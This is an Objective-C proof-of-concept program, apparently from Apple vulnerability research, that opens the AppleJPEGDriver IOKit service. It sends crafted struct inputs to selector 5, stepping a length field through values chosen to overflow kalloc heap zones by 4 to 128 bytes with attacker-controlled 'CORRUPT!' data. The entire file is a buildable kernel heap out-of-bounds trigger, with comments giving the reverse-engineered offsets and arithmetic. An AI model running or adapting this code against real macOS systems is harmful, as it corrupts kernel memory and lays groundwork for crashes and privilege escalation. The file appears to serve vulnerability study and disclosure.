/*
 * v047_precise_oob.m — Precise 4-byte OOB in kalloc.6144
 *
 * From assembly RE: input+0x7C = 0x1804 causes vector::resize(0x601)
 * which requests 6148 bytes from kalloc.6144 (max 6144 bytes).
 * memmove copies 6148 bytes → 4 bytes overflow past allocation.
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -O2 -fobjc-arc \
 *         -o v047_precise_oob v047_precise_oob.m
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>

int main() {
    int logfd = open("/Users/dmaynor/code/apple-vuln-research/.tmp/v047-precise-oob.log",
                     O_WRONLY | O_CREAT | O_TRUNC, 0644);

    printf("=== V-047 Precise 4-Byte OOB (kalloc.6144 boundary) ===\n");
    printf("input+0x7C = 0x1804 → resize(0x601) → 6148 bytes requested\n");
    printf("kalloc.6144 gives 6144 → memmove copies 6148 → 4 byte overflow\n\n");

    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { printf("not found\n"); return 1; }
    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr) { printf("open fail: 0x%x\n", kr); return 1; }
    printf("[+] Opened\n");

    uint8_t input[4096];
    uint8_t output[4096];

    /* Test various values at +0x7C that cross zone boundaries */
    uint32_t test_values[] = {
        0x1800,  /* exactly 6144 — no overflow */
        0x1804,  /* 6148 — 4 byte overflow in kalloc.6144 */
        0x1808,  /* 6152 — 8 byte overflow */
        0x1810,  /* 6160 — 16 byte overflow */
        0x1840,  /* 6208 — 64 byte overflow */
        0x1880,  /* 6272 — 128 byte overflow */
        0x1000,  /* exactly 4096 — no overflow */
        0x1004,  /* 4100 — 4 byte overflow in kalloc.4096 */
        0x1010,  /* 4112 — 16 byte overflow */
        0x0800,  /* 2048 — no overflow */
        0x0804,  /* 2052 — 4 byte overflow in kalloc.2048 */
    };
    int ntests = sizeof(test_values) / sizeof(test_values[0]);

    for (int i = 0; i < ntests; i++) {
        memset(input, 0, sizeof(input));

        /* Validation fields */
        *(uint32_t *)(input + 0x04) = 0x200;
        *(uint32_t *)(input + 0x0c) = 0x10;
        *(uint32_t *)(input + 0x14) = 0x40;
        *(uint32_t *)(input + 0x18) = 0x40;
        *(uint32_t *)(input + 0x1c) = 0;
        *(uint64_t *)(input + 0x30) = 1;       /* IOSurface mode */

        /* Precise OOB value */
        *(uint32_t *)(input + 0x7C) = test_values[i];

        /* Attacker data */
        for (int j = 0x84; j < 4096 - 7; j += 8)
            memcpy(input + j, "CORRUPT!", 8);

        char line[128];
        int len = snprintf(line, sizeof(line),
            "test %d: 0x7C=0x%04x resize=%u req_bytes=%u\n",
            i, test_values[i], test_values[i] >> 2,
            (test_values[i] & ~3u));
        printf("%s", line);
        if (logfd >= 0) { write(logfd, line, len); fcntl(logfd, F_FULLFSYNC); }

        size_t outsz = sizeof(output);
        kr = IOConnectCallStructMethod(conn, 5, input, sizeof(input),
                                       output, &outsz);

        len = snprintf(line, sizeof(line), "  → 0x%08x\n", kr);
        printf("%s", line);
        if (logfd >= 0) { write(logfd, line, len); fcntl(logfd, F_FULLFSYNC); }
    }

    IOServiceClose(conn);
    close(logfd);
    printf("\n[*] Done. If we survived, no PGZ-caught OOB on these values.\n");
    printf("[*] If we crashed, check the log for which value triggered it.\n");
    return 0;
}
